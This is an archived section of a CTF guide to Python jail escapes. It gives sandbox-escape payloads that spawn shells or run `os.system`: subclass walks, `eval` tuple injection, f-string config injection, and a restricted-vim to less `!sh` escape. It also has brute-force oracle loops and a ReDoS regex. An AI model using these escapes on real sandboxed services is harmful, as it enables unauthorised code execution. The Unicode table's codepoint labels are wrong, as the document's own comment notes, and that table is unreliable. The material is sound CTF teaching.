# CTF Misc - Python Jails (archived sections)

<!-- Moved out of ctf-misc/pyjails.md by the diet (step 5). Each block below is the pre-diet text of
     one section or line range; reduced sections are archived whole, including the
     lines that stayed in the live file. See DIET_REPORT.md. -->

<!-- diet: archive | concept | pre-diet lines 52-64 | Generic error-message-to-filter-type table; any model derives this from the error text. -->
## Identifying Jail Type

**Error patterns reveal filtering:**

| Error Pattern | Meaning | Approach |
|---------------|---------|----------|
| `name not allowed: X` | Identifier blacklist | Unicode, hex escapes |
| `unknown function: X` | Function whitelist | Brute-force names |
| `node not allowed: X` | AST filtering | Avoid blocked syntax |
| `binop types must be int/bool` | Type restrictions | Use int operations |

---

<!-- diet: archive | concept | pre-diet lines 65-99 | Generic probe lists and a brute-force loop for enumerating what a jail blocks. -->
## Systematic Enumeration

### Test Basic Features
```python
tests = [
    ("1+1", "arithmetic"),
    ("True", "booleans"),
    ("'hello'", "string literals"),
    ("'\\x41'", "hex escapes"),
    ("1==1", "comparison"),
]
```

### Test Blocked AST Nodes
```python
blocked_tests = [
    ("'a'+'b'", "string concat"),
    ("'ab'[0]", "indexing"),
    ("''.join", "attribute access"),
    ("[1,2]", "lists"),
    ("lambda:1", "lambdas"),
]
```

### Brute-Force Function Names
```python
import string
for c in string.printable:
    result = test(f"{c}(65)")
    if "unknown function" not in result:
        print(f"FOUND: {c}()")
```

---

<!-- diet: archive | concept | pre-diet lines 100-136 | Binary/linear search over a comparison oracle is textbook; the L/Q/S naming is already in the SKILL.md index row. -->
## Oracle-Based Challenges

**Common functions:** `L()`, `Q(i, x)`, `S(guess)`
- `L()` = length of secret
- `Q(i, x)` = compare position i with value x
- `S(guess)` = submit answer

### Binary Search
```python
def find_char(i):
    lo, hi = 32, 127
    while lo < hi:
        mid = (lo + hi) // 2
        cmp = query(i, mid)
        if cmp == 0:
            return chr(mid)
        elif cmp == -1:  # mid < flag[i]
            lo = mid + 1
        else:
            hi = mid - 1
    return chr(lo)

flag_len = int(test("L()"))
flag = ''.join(find_char(i) for i in range(flag_len))
```

### Linear Search
```python
for i in range(flag_len):
    for c in range(32, 127):
        if query(i, c) == 0:
            flag += chr(c)
            break
```

---

<!-- diet: archive | concept | pre-diet lines 137-148 | Hex-escape string building is textbook. -->
## Building Strings Without Concat

```python
# Hex escapes
"'\\x66\\x6c\\x61\\x67'"  # => 'flag'

def to_hex_str(s):
    return "'" + ''.join(f'\\x{ord(c):02x}' for c in s) + "'"
```

---

## Classic Escape Techniques

<!-- diet: archive | concept | pre-diet lines 151-156 | Classic __mro__/__subclasses__ walk in outline. -->
### Via Class Hierarchy
```python
''.__class__.__mro__[1].__subclasses__()
# Find <class 'os._wrap_close'>
```

<!-- diet: archive | concept | pre-diet lines 157-161 | exec(compile(__import__('os')...)) is textbook. -->
### Compile Bypass
```python
exec(compile('__import__("os").system("sh")', '', 'exec'))
```

<!-- diet: reduce | concept | pre-diet lines 162-212 | NFKC identifier normalisation is well known; kept the PEP statement and the pitfall that getattr/vars/__dict__ do not normalise. The table's codepoint labels are wrong (U+1D41F is bold f, superscripts are not identifier chars) and the scan is a generic loop. -->
### Unicode Bypass — NFKC Normalization

Python identifiers are NFKC-normalized at parse time (PEP 3131 / PEP 672). A blocklist that checks raw source bytes misses the normalized form. `unicodedata.normalize('NFKC', s)` collapses many visually-distinct codepoints to ASCII.

| Family | Example codepoints | NFKC result | Use |
|--------|-------------------|-------------|-----|
| Fullwidth Latin | `U+FF45` `ｅ` `U+FF56` `ｖ` `U+FF41` `ａ` `U+FF4C` `ｌ` | `e` `v` `a` `l` | `ｅｖａｌ` → `eval` |
| Mathematical alphanumerics | `U+1D41F` `𝐩` / `U+1D48D` `𝒓` / `U+1D4EA` `𝔦` / `U+1D45B` `𝑛` / `U+1D465` `𝑡` | `p` `r` `i` `n` `t` | `𝐩rint` → `print` (see nuance below) |
| Ligatures | `U+FB01` `ﬁ` | `fi` (two chars) | `ﬁle` → `file` |
| Superscripts / subscripts | `U+00B2` `²` `U+2082` `₂` | `2` | `__class__` via `__class²__` tricks |
| Compatibility decompositions | `U+2460` `①` / `U+00BD` `½` | `1` / `1⁄2` | Numeric bypass |

**Brute-force search for NFKC collisions** (`cp in range(0x10000)` — extend to `0x1FFFF` for math alphanum):

```python
import unicodedata

blocklist = {"eval", "exec", "import", "open", "os"}  # example

for cp in range(0x10000):
    c = chr(cp)
    n = unicodedata.normalize('NFKC', c)
    if n in blocklist or any(b in n for b in blocklist):
        print(f"U+{cp:04X} {c!r} -> {n!r}")
    # For multi-char NFKC (e.g. ﬁ -> fi), check len>1:
    #   if "fi" in n: ...

# Math alphanumerics live in U+1D400..U+1D7FF — scan separately:
for cp in range(0x1D400, 0x1D800):
    c = chr(cp)
    n = unicodedata.normalize('NFKC', c)
    if n.isascii() and n.isalpha():
        print(f"U+{cp:04X} {c} -> {n}")
```

**PEP 3131 parsing note:** Identifier NFKC normalization (PEP 3131, since Python 3.0) happens *after* tokenization but *before* AST construction. That means `unicodedata.normalize('NFKC', s)` is the exact transform the parser applies. A filter that runs `if "eval" in user_source: block` is bypassed by `ｅｖａｌ`, but a filter that does `unicodedata.normalize('NFKC', user_source)` before checking is not. Always test both raw and NFKC-normalized views.

**Nuance — `getattr` does NOT normalize:** `getattr(obj, '𝐩rint')` looks up the literal attribute name `𝐩rint` (U+1D41F etc.) without NFKC folding. Only *source-code parsing* normalizes. So `𝐩rint(1)` in source becomes `print(1)` at parse time, but `getattr(__builtins__, '𝐩rint')` fails — you need `getattr(__builtins__, unicodedata.normalize('NFKC', '𝐩rint'))` or just `getattr(__builtins__, 'print')`. The same applies to `vars()`, `__dict__` keys, and `eval`'d strings constructed at runtime — they are not re-parsed unless fed back through `compile`/`eval`/`exec`. <!-- audit-ok -->

```python
# Works (parsed → NFKC → print)
𝐩rint("hello")  # source contains U+1D41F 𝐩 — parser normalizes to print

# Fails (runtime lookup, no normalization)
getattr(__builtins__, '𝐩rint')  # KeyError / AttributeError

# Works (explicit normalize at runtime)
import unicodedata
getattr(__builtins__, unicodedata.normalize('NFKC', '𝐩rint'))
```

<!-- diet: archive | concept | pre-diet lines 213-220 | format-string attribute access and vars() are textbook getattr substitutes. -->
### Getattr Alternatives
```python
"{0.__class__}".format('')
vars(''.__class__)
```

---

<!-- diet: archive | concept | pre-diet lines 252-287 | Mastermind-style position/character search loops are generic. -->
## Mastermind-Style Jails

**Output interpretation:**
```text
function("aaa...") => "1 0"  # 1 exists wrong pos, 0 correct
```

### Find Input Length
```python
for length in range(1, 50):
    result = test('a' * length)
    print(f"len={length}: {result}")
```

### Find Characters
```python
for c in charset:
    result = test(c * SECRET_LEN)
    if result[0] + result[1] > 0:
        print(f"{c}: count={result[0] + result[1]}")
```

### Find Positions
```python
known = ""
for pos in range(SECRET_LEN):
    for c in candidate_chars:
        test_str = known + c + 'Z' * (SECRET_LEN - len(known) - 1)
        result = test(test_str)
        if result[1] > len(known):
            known += c
            break
```

---

<!-- diet: archive | concept | pre-diet lines 288-308 | pwntools connect/send/recv boilerplate. -->
## Server Communication

```python
from pwn import *
context.log_level = 'error'

def test_with_delay(cmd, delay=5):
    r = remote('host', port, timeout=20)
    r.sendline(cmd.encode())
    import time
    time.sleep(delay)
    try:
        return r.recv(timeout=3).decode()
    except:
        return None
    finally:
        r.close()
```

---

<!-- diet: reduce | concept | pre-diet lines 309-325 | Kept the evil magic-file regex line; the timing helper is a generic requests stopwatch. -->
## Magic File ReDoS

**Evil magic file:**
```text
0 regex (a+)+$ Vulnerable pattern
```

**Timing oracle:**
```python
def measure(payload):
    start = time.time()
    requests.post(URL, data={'magic': payload})
    return time.time() - start
```

---

## Decorator-Based Escape (No Call, No Quotes, No Equals)

<!-- diet: archive | concept | pre-diet lines 455-468 | f.__globals__['__builtins__'] / C.__init__.__globals__ is textbook; References line goes with it. -->
### When __loader__ Is Not Available

If `__loader__` isn't in scope but you have any function object `f`:
- `f.__class__` → function type
- `f.__globals__` → module globals where `f` was defined
- `f.__globals__["__builtins__"]` → real builtins (if `f` is from a normal module)

If you have a class `C`:
- `C.__init__.__globals__` → globals of the module defining `C`

**References:** 0xL4ugh CTF 2025 "Ergastulum" (442pts, Elite), GCTF 2022 "Treebox"

---

<!-- diet: reduce | writeup | pre-diet lines 518-537 | 2018 writeup; key-insight line carries tuple injection via commas, \x5f underscore bypass and stored-variable eval. -->
## Python eval() Jail Escape via Tuple Injection (Codegate 2018)

When the server does `eval("your." + input + "()")`, inject a tuple to execute arbitrary code:

```python
# Server code: eval("your." + user_input + "()")
# Inject: dig(),eval(eval('raw\x5finput()')),
# Becomes: eval("your.dig(),eval(eval('raw\x5finput()')),()") 
# = tuple of (your.dig(), eval(arbitrary), None)

# Alternative: inject payload via Name variable during registration
# Name = "__import__('os').system('/bin/sh')"
# Input: dig(),eval(name),exit
# eval("your.dig(),eval(name),exit()") -> executes payload from name
```

**Key insight:** Python `eval()` on a comma-separated expression creates a tuple, allowing multiple expressions to execute. `\x5f` hex escapes bypass underscore blacklists. When direct code injection is blocked, store payload in a variable (registration name, environment) and reference it via `eval(varname)` in the eval context. The general pattern: if the server wraps your input in `eval("prefix" + input + "suffix")`, use commas to break out of the intended expression and inject additional expressions as tuple elements.

---

<!-- diet: reduce | writeup | pre-diet lines 538-558 | 2018 writeup; the Pattern line holds the full two-key recipe (heading is linked from SKILL.md and stays). -->
## Python f-string Config Injection via Stored eval (INShAck 2018)

**Pattern:** A config creator uses Python f-strings to render values. Store a payload as one config value, then reference it from another using eval(). Register key "a" with value `__import__("os").system("cat flag")`, then key "eval(a)" with value "{}".

```python
# Step 1: Store payload as config value
register_key("a", '__import__("os").system("cat flag.txt")')

# Step 2: Create key whose name is eval(a) with empty format placeholder
register_key("eval(a)", "{}")

# Step 3: When config renders f"eval(a) = {value}",
# the f-string evaluates eval(a) in the key position,
# executing the stored payload
show_config()  # triggers f-string rendering -> RCE
```

**Key insight:** Python f-strings evaluate expressions in curly braces at render time. If config keys or values are rendered in f-strings, storing `eval(stored_key)` as a key name causes arbitrary code execution when the config is displayed. Two-step: store payload as value, reference via eval in key name.

---

<!-- diet: archive | concept | pre-diet lines 559-569 | Hint-to-meaning table for specific old challenges; points at sections that are archived. -->
## Hints Cheat Sheet

| Hint | Meaning |
|------|---------|
| "I love chars" | Single-char functions |
| "No words" | Multi-char blocked |
| "Oracle" | Query functions to leak |
| "knight/chess" | Mastermind game |

---

<!-- diet: reduce | writeup | pre-diet lines 570-594 | 2013 writeup of the classic subclasses walk; kept the one line naming the catch_warnings -> linecache -> os chain and the index-varies caveat. -->
## func_globals to Module Chain Traversal (PlaidCTF 2013)

**Pattern:** Access `os.system` through the `func_globals` dictionary of a loaded class's method, without importing any modules.

```python
# Step 1: Find catch_warnings in subclass list (commonly index 49 or 59)
[x for x in ().__class__.__base__.__subclasses__()
    if x.__name__ == "catch_warnings"][0]

# Step 2: Access func_globals via __init__ or __repr__
g = ().__class__.__base__.__subclasses__()[59].__init__.func_globals
# Python 2: .__init__.im_func.func_globals
# Python 3: .__init__.__globals__

# Step 3: Traverse module chain: warnings → linecache → os
g["linecache"].__dict__["os"].system("cat /flag.txt")

# One-liner:
().__class__.__base__.__subclasses__()[59].__init__.__globals__["linecache"].__dict__["os"].system("id")
```

**Key insight:** The `warnings.catch_warnings` class is almost always loaded. Its `__init__.__globals__` contains a reference to `linecache`, which imports `os`. This chain avoids direct `import` statements. The subclass index varies by Python version — enumerate with `[(i,x.__name__) for i,x in enumerate(''.__class__.__mro__[1].__subclasses__())]`.

---

<!-- diet: archive | concept | pre-diet lines 617-649 | Name mangling, co_consts and __doc__ are plain textbook Python; nothing challenge-specific survives. -->
## Python Name Mangling and Attribute Access (Tokyo Westerns 2017)

Three sandbox escape vectors that exploit Python's name visibility model.

**1. Name mangling bypass:** Python "private" `__method` names in a class are stored as `_ClassName__method`. They are accessible via `dir()` and `getattr()` — not truly private.

```python
# Name mangling bypass
getattr(obj, dir(obj)[0])()  # calls _ClassName__method
```

**2. Function constant leakage:** All string literals inside a function body are stored in `func_code.co_consts` (Python 2) or `__code__.co_consts` (Python 3) and are readable from outside.

```python
# func_code local variable leak (Python 2)
func.func_code.co_consts  # reveals all string literals in function

# Python 3 equivalent
func.__code__.co_consts
```

**3. Module docstring as data store:** Module-level triple-quoted strings become `module.__doc__`, readable without needing file access.

```python
# Module docstring access
import target_module
target_module.__doc__  # reads module-level triple-quoted string
```

**Key insight:** Python `__` prefix is name-mangled, not truly private — `dir(obj)` + `getattr()` bypass it. `func_code.co_consts` exposes all literal constants defined inside a function. Module docstrings are always readable as `__doc__` without file access.

---

<!-- diet: reduce | writeup | pre-diet lines 650-665 | 2013 writeup; key insight (class attributes persist across eval calls, split payload over submissions) kept. -->
## Multi-Stage Payload with Class Attribute Persistence (PlaidCTF 2013)

**Pattern:** Store intermediate code fragments across multiple jail submissions by writing to class attributes of subclasses.

```python
# Stage 1: Store code fragment on a subclass
().__class__.__base__.__subclasses__()[-2].payload = "import os; os.system('cat /flag.txt')"

# Stage 2 (next submission): Retrieve and execute
exec(().__class__.__base__.__subclasses__()[-2].payload)
```

**Key insight:** Class attributes persist across separate `eval()`/`exec()` calls within the same process. If the jail limits input length but allows multiple submissions, split the payload across submissions using subclass attributes as storage. Use `IncrementalDecoder` or any persistent subclass as the storage target.

---

<!-- diet: reduce | writeup | pre-diet lines 666-690 | 2018 writeup; key-insight line keeps the K/keywordprg -> man -> less chain, other child-spawning commands and LESSSECURE=1. -->
## Restricted vim Escape via K (man) to :!sh (TokyoWesterns CTF 4th 2018)

**Pattern (shrine):** Sandbox launches a locked-down `vim` with `:shell`/`:!` mapped out and a secure-mode profile. Command-mode escapes are blocked, but normal-mode `K` (look up keyword under cursor via `keywordprg`, default `man`) still works. `man` internally paginates via `less`, and `less` itself has a documented shell-escape: typing `!sh` from the pager spawns a shell with the user's real privileges.

**Exploit steps:**
1. Open any file in the restricted vim (or create one inline with `vim -c 'new' -c 'put! =\"ls\"'`).
2. In normal mode, place the cursor on any identifier and press `K`. vim runs `man <word>`.
3. `man` pipes output to `less`. Inside `less`, press `!sh` and hit Enter — the pager fork/execs a real shell.
4. Alternatively, once inside `less` type `v` to launch `$EDITOR`; if `EDITOR=vim` is unset the default editor still allows shell escape via `:!`.

```text
vim file.txt        # restricted vim opens
(cursor on "ls")
K                   # runs `man ls` → pager `less`
!sh                 # less shell-escape → real shell
```

**Hardening signals to check first:** `keywordprg` value (`:set keywordprg?`), `secure` mode, whether `shell` option has been cleared, and the `LESSSECURE=1` environment variable. `LESSSECURE=1` specifically disables `!`, `|`, `v`, and `s` inside `less` — its absence is a green light for this escape.

**Key insight:** Restricted editors almost always leak via chained pagers and keyword lookups. Catalog every command that spawns a child process (`K`/`keywordprg`, `:grep`, `:make`, `gx` for URL open, `:Man`) before touching `:!`. If even one child process uses `less` or another escape-friendly pager without `LESSSECURE=1`, you have a shell.

**References:** TokyoWesterns CTF 4th 2018 — writeup 10859; GTFOBins `vim`/`less`/`man` entries

---

<!-- diet: reduce | writeup | pre-diet lines 691-721 | 2018 writeup; Pattern line states the substring filter and the dir()-index + getattr technique. -->
## dir() Attribute Lookup Escape Bypassing __class__ Blocklist (InCTF 2018)

**Pattern:** A sandbox substring-filters literal strings `__class__`, `__bases__`, `__subclasses__`, `eval`, and `import`, but `dir(obj)` is allowed and returns the attribute names as strings. Use `dir([])` to look up forbidden attribute names by index, then chain `getattr` calls to reach `object.__subclasses__()` without ever typing the blocked literals.

```python
# Blacklist: "__class__", "__subclasses__", "eval", "import", "exec"
# Allowed: dir(), getattr(), list literals, integer literals

# Step 1: find the index of "__class__" in dir([])
# dir([]) == ['__add__', '__class__', '__contains__', ...]
i_class = 1
base_attr = 34           # index of "__subclasses__" in dir(getattr([], dir([])[1]))

# Step 2: chain getattr with indexed dir() lookups
cls       = getattr([],  dir([])[i_class])           # list.__class__
base      = getattr(cls, dir(cls)[dir(cls).index("__base__")])   # object
subs      = getattr(base, dir(base)[base_attr])()    # list of all classes

# Step 3: find a useful class — often subprocess.Popen
for klass in subs:
    if "Popen" in getattr(klass, dir(klass)[dir(klass).index("__name__")]):
        break
klass(["/bin/sh", "-c", "cat flag"])
```

**Key insight:** `dir()` is a *data* function: it returns plain strings. A substring blocklist scanning the source never sees the blocked words because they are generated at runtime from attribute table bytes. Any Python jail that filters source text without AST walking is defeated by one layer of indirection — `dir`, `globals().get(key)`, or `vars(obj)[key]`. When auditing a jail, always ask: "does the filter see the literal or the *value*?". If it only sees the literal, `dir()` indexing is the shortest escape.

**References:** InCTF 2018 — The Most Secure File Uploader, writeup 11528
